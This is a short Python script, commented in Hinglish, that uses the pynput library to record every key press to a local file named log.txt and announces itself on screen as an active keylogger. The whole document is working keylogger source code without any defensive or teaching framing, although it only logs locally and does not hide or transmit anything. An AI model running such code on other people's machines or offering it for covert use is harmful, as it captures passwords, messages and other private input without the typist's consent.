from pynput import keyboard

# Yeh function har key press ko log file mein likhega
def on_press(key):
    try:
        with open("log.txt", "a") as f:
            # Key ko string mein convert karke likho
            f.write(str(key).replace("'", "") + "\n")
    except Exception as e:
        print(f"Error: {e}")

print("Keylogger active hai... (Stop karne ke liye Ctrl+C dabayein)")

# Keyboard listener ko start karo
with keyboard.Listener(on_press=on_press) as listener:
    listener.join()
